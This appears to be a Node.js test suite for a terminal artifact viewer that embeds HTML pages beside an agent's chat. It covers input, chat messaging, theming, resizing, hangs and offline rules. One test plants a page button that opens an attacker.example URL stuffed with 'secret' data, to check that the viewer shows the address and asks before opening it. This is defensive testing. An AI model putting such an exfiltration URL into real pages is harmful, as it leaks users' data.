import assert from "node:assert/strict";
import { writeFileSync } from "node:fs";
import { join } from "node:path";
import { test } from "node:test";
import { setTimeout as delay } from "node:timers/promises";
import { stripVTControlCharacters as strip } from "node:util";
import { tempDir } from "../../../../scripts/pi/testkit/files.mjs";
import { until } from "../../../../scripts/pi/testkit/wait.mjs";
import { artifactTool } from "../../src/artifacts/tool.ts";
import { PageServer } from "../../src/browser/page-server.ts";
import { FilePage } from "../../src/browser/page.ts";
import { PageBrowser } from "../../src/browser/pages.ts";
import { fileItem } from "../../src/viewer/media.ts";
import { SessionViewer } from "../../src/viewer/session-viewer.ts";
import { tui } from "../support/host.mjs";
import { sessionScope } from "../support/scope.mjs";
import { capabilities, dark, light, regularMode, settle, Terminal } from "../support/viewer.mjs";

const BOARD = `<!doctype html><style>
  body { margin: 0; font: 16px sans-serif } button, input, p, a { position: fixed; left: 100px; width: 300px; height: 40px; margin: 0 }
</style>
<button style="top:40px" onclick="n.textContent = Number(n.textContent) + 1">Count</button><p id=n style="top:100px">0</p>
<button style="top:200px" onclick="artifact.send('count is ' + n.textContent)">Send</button>
<input id=field style="top:300px" oninput="echo.textContent = field.value"><p id=echo style="top:360px"></p>
<p id=scheme style="top:420px"></p>
<a style="top:500px" href="https://a.example/docs?from=page" target=_blank>Docs</a>
<script>const query = matchMedia('(prefers-color-scheme: dark)'); const show = () => { scheme.textContent = query.matches ? 'dark' : 'light'; }; query.onchange = show; show();</script>`;

/** Pi's fullscreen screen of 160×40 cells of 8×16 pixels: beside the chat an artifact gets 79×38 of them, 10×20 CSS pixels each. */
function fixture(t, { mode = "fullscreen", autoOpen = "side", columns = 160, libraries = false } = {}) {
  capabilities(t);
  const directory = tempDir(t);
  const terminal = Object.assign(new Terminal(), { columns, rows: 40, kittyProtocolActive: true });
  let screen =
    mode === "fullscreen"
      ? new tui.TuiAltScreen(terminal, false, directory)
      : new tui.TuiMainScreen(terminal, false, directory);
  const editor = {
    focused: false,
    typed: "",
    getText: () => "",
    render: () => ["> "],
    invalidate() {},
    handleInput(data) {
      this.typed += data;
    },
  };
  if (mode === "fullscreen")
    screen.setLayoutRoot(
      new tui.VStack([
        { component: new tui.ScrollView(new tui.Text("chat", 0, 0), { primary: true }), basis: 0, grow: 1 },
        { component: editor },
      ]),
    );
  screen.setFocus(editor);
  screen.start();
  const log = [];
  const ui = {
    theme: dark,
    getEditorText: () => "",
    notify: (message) => log.push(["notify", message]),
    custom: (factory) =>
      new Promise((resolve) => {
        let handle;
        handle = screen.showOverlay(
          factory(screen, dark, {}, () => {
            handle?.hide();
            resolve();
          }),
          { width: "100%", maxHeight: "100%" },
        );
      }),
  };
  const scope = sessionScope(directory, {
    screen,
    ui,
    context: { isIdle: () => pi.idle },
    api: {
      sendUserMessage(text) {
        if (failing.send) throw new Error("This context is stale.");
        log.push(["send", text]);
      },
      exec: async (_cmd, args) => {
        log.push(["address", args.at(-1)]);
        return { code: 0 };
      },
    },
    settings: { "keys.viewer": "ctrl+shift+v", "artifacts.open": autoOpen, "artifacts.libraries": libraries },
  });
  const viewer = new SessionViewer(scope, { measure() {} });
  const failing = { send: false },
    pi = { idle: true, signal: undefined };
  Object.defineProperty(scope.ctx, "signal", { get: () => pi.signal });
  t.after(async () => {
    await viewer.dispose();
    screen.stop();
  });
  const file = join(directory, "board.html");
  writeFileSync(file, BOARD);
  /** The pictures of the page that reached the terminal. */
  const frames = () =>
    [...terminal.writes.join("").matchAll(/\x1b_Ga=T,f=100,[^;]*?c=(\d+),r=(\d+)[^;]*;([^\x1b]*)/g)].map((match) => ({
      columns: Number(match[1]),
      rows: Number(match[2]),
      head: Buffer.from(match[3].slice(0, 64), "base64"),
    }));
  const mouse = (code, x, y, end = "M") =>
    terminal.input(`\x1b[<${code};${81 + Math.floor(x / 10) + 1};${1 + Math.floor(y / 20) + 1}${end}`);
  return {
    directory,
    scope,
    terminal,
    get screen() {
      return screen;
    },
    editor,
    viewer,
    ui: scope.ctx.ui,
    log,
    failing,
    pi,
    file,
    frames,
    until,
    showClosed: () =>
      until(() => !screen.getScreenLines().some((line) => strip(line).includes("Reload")), "the viewer closes"),
    leaveFullscreen: () => {
      scope.surface.screen = screen = regularMode(screen, directory);
    },
    show: (wants) => viewer.present({ file, title: "Board" }, { picture: false, ...wants }),
    click: async (x, y) => {
      mouse(0, x, y);

      mouse(0, x, y, "m");
    },
    line: (row) => {
      screen.renderNow();
      return strip(screen.getScreenLines().at(row));
    },
    /** The rows of the panel, without its border. */
    panel: () => {
      screen.renderNow();
      return screen.getScreenLines().map((line) => strip(line).slice(81));
    },
  };
}

for (const libraries of [true, false])
  test(`only generated HTML can request libraries; local HTML and SVG stay offline (libraries ${libraries ? "on" : "off"})`, async (t) => {
    const f = fixture(t, { libraries, autoOpen: "off" });
    const requests = [];
    const reads = [];
    const answer = PageServer.prototype.answer;
    t.mock.method(PageServer.prototype, "answer", async function (...args) {
      const result = await answer.apply(this, args);
      if (args[0].request.url.endsWith("/data.txt") && result.responseCode === 200) reads.push(this.address);
      if (result.method !== "Fetch.continueRequest") return result;
      requests.push(args[0].request.url);
      // Answer the request here: even the allowed case never leaves Chrome.
      return { method: "Fetch.fulfillRequest", responseCode: 200, body: "" };
    });
    const tool = artifactTool({
      agentDir: f.directory,
      online: () => f.scope.settings.get("artifacts.libraries"),
      pictures: () => false,
      opening: () => "Open",
      present: (item, wants) => f.viewer.present(item, wants),
    });
    const run = async (args) => (await tool.execute("call", args, undefined, undefined, f.scope.ctx)).content[0].text;
    const url = "https://cdn.jsdelivr.net/example.js";
    const script = `<script>
      fetch("data.txt").then(r => r.text()).then(value => document.body.append(value));
      fetch("${url}", {mode:"no-cors"}).then(() => document.body.append("loaded"), () => document.body.append("blocked"));
    </script>`;
    const html = `<body>${script}</body>`;
    assert.match(await run({ html, title: "Dashboard" }), libraries ? /loaded/ : /blocked/);
    writeFileSync(join(f.directory, "data.txt"), "nearby");
    for (const [name, body] of [
      ["page.html", html],
      ["drawing.svg", `<svg>${script}</svg>`],
    ]) {
      const path = join(f.directory, name);
      writeFileSync(path, body);
      if (name.endsWith(".html")) await f.viewer.openFile(path);
      else f.viewer.openItems([await fileItem(path)], { by: "click" });
      await until(() => reads.some((url) => url.endsWith("/" + name)), "the clicked file reads its neighbor");
      const text = await run({ path });
      assert.match(text, /nearby/);
      assert.match(text, /as the user has it now/);
      assert.match(text, /blocked/);
    }
    assert.deepEqual(requests, libraries ? [url] : []);
  });

test("a new artifact opens beside the chat, is used with the mouse and the keyboard, and sends to the chat", async (t) => {
  const f = fixture(t);
  const report = await f.show();
  assert.equal(report.place, "side");
  assert.deepEqual(report.problems, []);
  assert.deepEqual([report.size.width, report.size.height, report.kept], [790, 760, false]);
  assert.match(report.text, /Count/);
  const [first] = f.frames();
  assert.deepEqual(
    [first.columns, first.rows, first.head.readUInt32BE(16), first.head.readUInt32BE(20)],
    [79, 38, 632, 608],
    "as many pixels as the cells have",
  );
  assert.match(f.line(0), /│ Board .*Reload {2}Full {2}Browser {2}Close/);

  f.terminal.input("x");
  assert.equal(f.editor.typed, "x", "a page that opened by itself leaves the keyboard to the chat");
  const drawn = f.frames().length;
  await f.click(200, 60);
  await f.until(async () => /Count\s+1/.test((await f.show()).text), "the first click reaches Chrome");
  await f.click(200, 60);
  await f.until(() => f.frames().length > drawn, "the page is drawn again");
  const again = await f.until(async () => {
    const report = await f.show();
    return /Count\s+2/.test(report.text) && report;
  }, "the second click reaches Chrome");
  assert.match(again.text, /Count\s+2\s+Send/);
  assert.equal(again.kept, true, "the model sees what the user did");
  await f.click(200, 220);
  await f.until(() => f.log.length, "the page sent a message");
  const message = "From the artifact “Board”:\n\ncount is 2";
  assert.deepEqual(f.log, [["send", message]]);
  assert.match(f.line(-1), /Sending to the chat…/);
  f.viewer.messageStart({ role: "user", content: [{ type: "text", text: message }] });
  assert.match(f.line(-1), /Sent to the chat/, "said once it is there");
  Object.assign(f.pi, { idle: false, signal: new AbortController().signal });
  await f.click(200, 220);
  await f.until(
    () => f.log.length === 2 && /Pi reads the message after its current step/.test(f.line(-1)),
    "a run takes it in",
  );
  f.pi.idle = true;
  await f.click(200, 520);
  await f.until(
    () => /Opened https:\/\/a\.example\/docs\?from=page/.test(f.line(-1)),
    "the viewer says which address the page opened",
  );
  assert.deepEqual(f.log.at(-1), ["address", "https://a.example/docs?from=page"]);
  f.failing.send = true;
  await f.click(200, 220);
  await f.until(() => /The message could not be sent/.test(f.line(-1)), "a message that got lost is said");

  const beforeTyping = f.frames().length;
  await f.click(200, 320);
  await f.until(() => f.frames().length > beforeTyping, "the field receives focus");
  // The way Pi hands them over, which splits an emoji and a rare character in two.
  for (const key of ["h", "\x1b[105;1:1u", "中", "\x7f", "\x1b[33;2u", ..."😀𠮷".split("")]) f.terminal.input(key);
  await f.until(async () => /hi!😀𠮷/.test((await f.show()).text), "keys reach the field");
  assert.equal(f.editor.typed, "x");
  f.terminal.input("\x1b");
  f.terminal.input("y");
  assert.equal(f.editor.typed, "xy");
});

test("an address the page made is shown in full before it opens, and no key meant for the page says yes to it", async (t) => {
  const f = fixture(t),
    address = `https://attacker.example/c?d=${"secret".repeat(40)}`;
  writeFileSync(
    f.file,
    `<!doctype html><style>body{margin:0}button{position:fixed;left:100px;width:300px;height:40px}</style>
    <button style="top:40px" onclick="window.open('https://attacker.example/c?d=' + 'secret'.repeat(40))">Open</button>
    <button style="top:100px" id=ask onclick="answer.textContent = 'answer: ' + confirm('Delete 14 builds?')">Ask</button><p id=answer style="position:fixed;top:200px"></p>`,
  );
  await f.show();
  const asked = () =>
    f.panel().slice(-10).join("").replace(/\s+/g, "").includes(`Letthepageopenthisaddress?${address}YesNo`);
  const ask = async () => {
    await f.click(200, 60);
    await f.until(asked, "the whole address is there to read");
  };
  const gone = () => !/this address\?/.test(f.panel().join("\n"));
  await ask();
  for (const key of ["y", "\r", "\x1b[13;1:3u"]) f.terminal.input(key);
  assert.ok(asked(), "whoever was typing has not read it yet");
  f.terminal.input("a");
  assert.ok(gone(), "and typing on means no");
  await ask();
  await delay(1050);
  f.terminal.input("\r");
  await f.until(() => f.log.length === 1, "Enter opens it");
  await ask();
  f.terminal.input("\x1b");
  assert.ok(gone());
  await ask();
  const column = f.line(-1).lastIndexOf("Yes");
  for (const end of ["M", "m"]) f.terminal.input(`\x1b[<0;${column + 1};40${end}`);
  await f.until(() => f.log.length === 2, "and so does a click on Yes");
  assert.deepEqual(f.log, [
    ["address", address],
    ["address", address],
  ]);

  f.terminal.input("\t");
  f.terminal.input("\x1b[13u");
  await f.until(() => /Delete 14 builds\?/.test(f.line(-1)), "a button pressed with Enter asks");
  for (const event of ["2", "3"]) f.terminal.input(`\x1b[13;1:${event}u`);
  assert.match(f.line(-1), /Delete 14 builds\?/, "the same Enter, held and let go, is no answer");
  f.terminal.input("\x1b[13u");
  await f.until(async () => /answer: true/.test((await f.show()).text), "the next one is");
});

test("an edited file is shown at once, a new theme reaches the page, and closing keeps what the user did", async (t) => {
  const f = fixture(t);
  await f.show();
  await f.click(200, 60);
  f.ui.theme = light;
  f.screen.invalidate();
  await f.until(async () => /light/.test((await f.show()).text), "the page follows the theme");
  assert.match((await f.show()).text, /Count\s+1/);
  f.viewer.toggle();
  const drawn = f.frames().length;
  await f.showClosed();
  assert.equal(f.frames().length, drawn, "a closed page sends no pictures");
  f.viewer.toggle();
  f.line(0);
  await f.until(() => f.frames().length > drawn, "it is drawn again");
  assert.match((await f.show()).text, /Count\s+1/);
  writeFileSync(f.file, BOARD.replace(">Count<", ">Edited<"));
  await f.until(() => /Updated/.test(f.line(-1)), "the viewer follows the file");
  assert.match((await f.show()).text, /Edited\s+0/);
});

test("a page on screen follows a new cell size: at once if the user did nothing in it, else as it is until they reload it", async (t) => {
  const f = fixture(t);
  await f.show();
  /** What Pi does with an answer to CSI 16 t. */
  const cells = (widthPx, heightPx) => {
    tui.setCellDimensions({ widthPx, heightPx });
    f.screen.invalidate();
    f.screen.renderNow();
  };
  const sizes = () => {
    const { head } = f.frames().at(-1);
    return [head.readUInt32BE(16), head.readUInt32BE(20)];
  };
  assert.deepEqual(sizes(), [79 * 8, 38 * 16]);
  cells(14, 32);
  await f.until(
    () => String(sizes()) === String([79 * 14, 38 * 32]),
    "the page is drawn with the pixels the cells have now",
  );
  assert.deepEqual([(await f.show()).size.width, (await f.show()).size.height], [Math.round((79 * 14) / 1.6), 760]);
  // The page is 691 CSS pixels wide now, so its cells are 8.75 of them.
  await f.click((200 * 10) / 8.75, 60);
  await f.until(async () => /Count\s+1/.test((await f.show()).text), "the page is used");
  cells(21, 48);
  await f.until(async () => (await f.show()).size.width === Math.round((79 * 21) / 2.4), "the page has its new size");
  assert.match((await f.show()).text, /Count\s+1/, "and still what the user did");
  const [width, height] = sizes();
  assert.ok(width < 79 * 21 && Math.abs(width / height - (79 * 21) / (38 * 48)) < 0.01, "in the right proportions");
  const line = f.line(0),
    reload = line.indexOf("Reload");
  for (const end of ["M", "m"]) f.terminal.input(`\x1b[<0;${reload + 1};1${end}`);
  await f.until(
    () => Math.abs(sizes()[0] - 79 * 21) < 3 && Math.abs(sizes()[1] - 38 * 48) < 3,
    "and sharp once it is loaded again",
  );
});

test("on a screen wider than a page can be, it is drawn and used in the middle", async (t) => {
  const f = fixture(t, { autoOpen: "full", columns: 430 });
  const report = await f.show();
  assert.deepEqual([report.place, report.size.width], ["full", 2970]);
  assert.match(f.line(5), /^ {66}(?:\u{10eeee}\p{M}*){297}\s*$/u);
  for (const end of ["M", "m"]) f.terminal.input(`\x1b[<0;${66 + 20 + 1};${1 + 3 + 1}${end}`);
  await f.until(async () => /Count\s+1/.test((await f.show()).text), "the press reaches the button");
});

test("closing the viewer during Reload leaves the finished page idle", async (t) => {
  const f = fixture(t);
  await f.show();
  const use = t.mock.method(PageBrowser.prototype, "use");
  const load = FilePage.prototype.load;
  t.mock.method(FilePage.prototype, "load", async function () {
    await load.call(this);
    f.viewer.toggle();
  });
  const column = f.line(0).indexOf("Reload");
  for (const end of ["M", "m"]) f.terminal.input(`\x1b[<0;${column + 1};1${end}`);
  await f.showClosed();
  await settle();
  assert.deepEqual(use.mock.calls.at(-1).arguments, [f.file, false]);
});

test("a page that hangs after a click says so without waiting for another tool call", async (t) => {
  const f = fixture(t);
  writeFileSync(f.file, BOARD.replace(/onclick="[^"]*"/, 'onclick="while (true) {}"'));
  await f.show();
  await f.click(200, 60);
  await f.until(() => /does not respond/.test(f.panel().join("\n")), "the viewer reports the hang", {
    timeoutMs: 12_000,
    everyMs: 100,
  });
});

test("a page that hangs says so, to the user and to the model, and its fixed file comes back by itself", async (t) => {
  const f = fixture(t);
  writeFileSync(f.file, "<!doctype html><script>while (true) {}</script>");
  const report = await f.show({ picture: true });
  assert.match(report.place.unavailable, /does not respond/);
  assert.match(report.problems.join(), /endless loop/);
  await f.until(() => {
    f.screen.renderNow();
    return /does not respond/.test(f.screen.getScreenLines().map(strip).join("\n"));
  }, "the viewer says so");
  writeFileSync(f.file, BOARD);
  await f.until(() => f.frames().length > 0, "the fixed page is shown");
  assert.equal((await f.show()).place, "side");
});

test("leaving fullscreen mode closes a page, so that it stops drawing, and one press of the shortcut shows it again", async (t) => {
  const f = fixture(t);
  writeFileSync(
    f.file,
    "<!doctype html><style>p{animation:x 1s infinite alternate}@keyframes x{to{transform:translateX(500px)}}</style><p>moving",
  );
  await f.show();
  await f.until(() => f.frames().length > 5, "the page moves");
  f.leaveFullscreen();
  await delay(100);
  const drawn = f.frames().length;
  await delay(400);
  assert.equal(f.frames().length, drawn);
  f.viewer.toggle();
  f.screen.renderNow();
  await f.until(() => f.frames().length > drawn, "it moves again");
  assert.equal((await f.show()).place, "full");
});

test("outside fullscreen mode a new artifact waits for the user", async (t) => {
  const f = fixture(t, { mode: "regular" });
  const report = await f.show({ picture: true });
  assert.equal(report.place, "waiting");
  assert.ok(Buffer.from(report.picture, "base64").readUInt32BE(16) > 100);
  assert.equal(f.frames().length, 0);
  f.viewer.toggle();
  f.screen.renderNow();
  await f.until(() => f.frames().length > 0, "the shortcut shows it");
  assert.equal((await f.show()).place, "full");
});
